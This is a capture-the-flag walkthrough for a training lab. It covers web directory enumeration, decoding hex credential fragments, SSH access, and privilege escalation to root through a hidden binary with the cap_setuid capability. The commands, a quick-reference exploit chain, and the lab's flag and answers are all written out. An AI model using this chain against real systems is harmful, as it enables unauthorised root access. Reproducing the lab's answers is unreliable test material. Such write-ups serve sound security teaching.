Challenge: SecureCorp Capability Abuse Lab
Difficulty: Hard
Category: Web Recon + Hex Decoding + Linux Capability Escalation

🚀 Step-by-Step Exploitation

🔹 Step 1 — Access the Web Portal
1.1 Navigate to the target:
http://<IP>/

1.2 Observe the interface:
- Professional internal portal with navigation and stats dashboard
- ℹ️ System Notice box contains two hints:
  • "Check /usr/local/bin/ for diagnostic tools"
  • "Legacy config fragments available at /assets/ for audit verification"

💡 Note: The `/assets/` hint suggests web-accessible configuration files

🔹 Step 2 — Discover Credentials via Web Enumeration
2.1 Enumerate web directories:
ffuf -u http://<IP>/FUZZ -w /usr/share/wordlists/dirb/common.txt

2.2 Discover /assets/ directory:
[+] Status: 200  [Size: 9]  /assets/

2.3 List contents:
curl -s http://<IP>/assets/
# Or enumerate:
ffuf -u http://<IP>/assets/FUZZ -w /usr/share/wordlists/dirb/common.txt

2.4 Download credential fragments:
curl -s http://<IP>/assets/config.a  # Output: 6f706572
curl -s http://<IP>/assets/config.b  # Output: 61746f72
curl -s http://<IP>/assets/config.c  # Output: 6f7040313233

2.5 Decode hex to ASCII:
# Combine username fragments and decode
echo -n "6f70657261746f72" | xxd -r -p
# Output: operator

# Decode password
echo -n "6f7040313233" | xxd -r -p
# Output: op@123

✅ Credentials recovered:
Username: operator
Password: op@123

🔹 Step 3 — Gain SSH Access
3.1 Connect to target:
ssh operator@<IP>
Password: op@123

3.2 Verify access:
$ whoami
operator

$ id
uid=1001(operator) gid=1001(operator) groups=1001(operator)

$ pwd
/home/operator

$ ls -la
total 24
drwxr-x--- 2 operator operator 4096 Apr 14 07:54 .
drwxr-xr-x 3 root     root     4096 Apr 14 07:54 ..
-rw-r--r-- 1 operator operator  220 Apr 14 07:54 .bashrc
-rw-r--r-- 1 operator operator  377 Apr 14 07:54 .profile
-rw-r--r-- 1 operator operator   89 Apr 14 07:54 README.txt

3.3 Check README for additional hints:
cat ~/README.txt
# Output: "Hint: Debug utilities in /usr/local/bin/"

🔹 Step 4 — Enumerate Suspicious Binaries
4.1 List contents of hinted directory:
ls -la /usr/local/bin/

4.2 Response:
total 24
drwxr-xr-x 2 root root 4096 Apr 14 07:54 .
drwxr-xr-x 1 root root 4096 Apr 14 07:54 ..
-rwxr-xr-x 1 root root 16504 Apr 14 07:54 .sysdiag  ← Hidden binary!

4.3 Check file capabilities:
getcap /usr/local/bin/.sysdiag

4.4 Response:
/usr/local/bin/.sysdiag = cap_setuid+ep

🎯 Critical Finding: Binary has CAP_SETUID capability → can change UID to root

🔹 Step 5 — Analyze the Binary
5.1 Check basic info:
file /usr/local/bin/.sysdiag
# Output: ELF 64-bit LSB executable, x86-64, dynamically linked

5.2 Extract strings to find hidden logic:
strings /usr/local/bin/.sysdiag | grep -i "key\|usage\|invalid"

5.3 Response:
Usage: %s <key>
Invalid key
s3cur3_k3y
/bin/bash

🎯 Key Discovery: Binary expects argument "s3cur3_k3y" to trigger privilege escalation

5.4 Optional: Full reverse engineering with Ghidra/radare2
# Decompile to understand logic:
# if (strcmp(argv[1], "s3cur3_k3y") == 0) { setuid(0); system("/bin/bash"); }

🔹 Step 6 — Exploit the Capability
6.1 Run the binary with the correct key:
/usr/local/bin/.sysdiag s3cur3_k3y

6.2 Response:
# whoami
root

# id
uid=0(root) gid=0(root) groups=0(root)

# pwd
/root

✅ Success! Root shell obtained via capability abuse

🔹 Step 7 — Retrieve the Flag
7.1 Navigate to flag location:
cd /root/secure

7.2 Read the flag:
cat flag.txt

7.3 Response:
flag{reverse_capability_root}

🏁 Final Flag: flag{reverse_capability_root}

📋 Quick Reference: Full Exploit Chain

```bash
# 1. Web Enumeration
ffuf -u http://<IP>/FUZZ -w /usr/share/wordlists/dirb/common.txt

# 2. Download hex fragments
curl -s http://<IP>/assets/config.a  # 6f706572
curl -s http://<IP>/assets/config.b  # 61746f72
curl -s http://<IP>/assets/config.c  # 6f7040313233

# 3. Decode credentials
echo -n "6f70657261746f72" | xxd -r -p  # operator
echo -n "6f7040313233" | xxd -r -p        # op@123

# 4. SSH Access
ssh operator@<IP>  # Password: op@123

# 5. Find capability binary
ls -la /usr/local/bin/.sysdiag
getcap /usr/local/bin/.sysdiag  # cap_setuid+ep

# 6. Reverse engineer key
strings /usr/local/bin/.sysdiag | grep -i key  # s3cur3_k3y

# 7. Exploit capability
/usr/local/bin/.sysdiag s3cur3_k3y  # → root shell

# 8. Get flag
cat /root/secure/flag.txt  # flag{reverse_capability_root}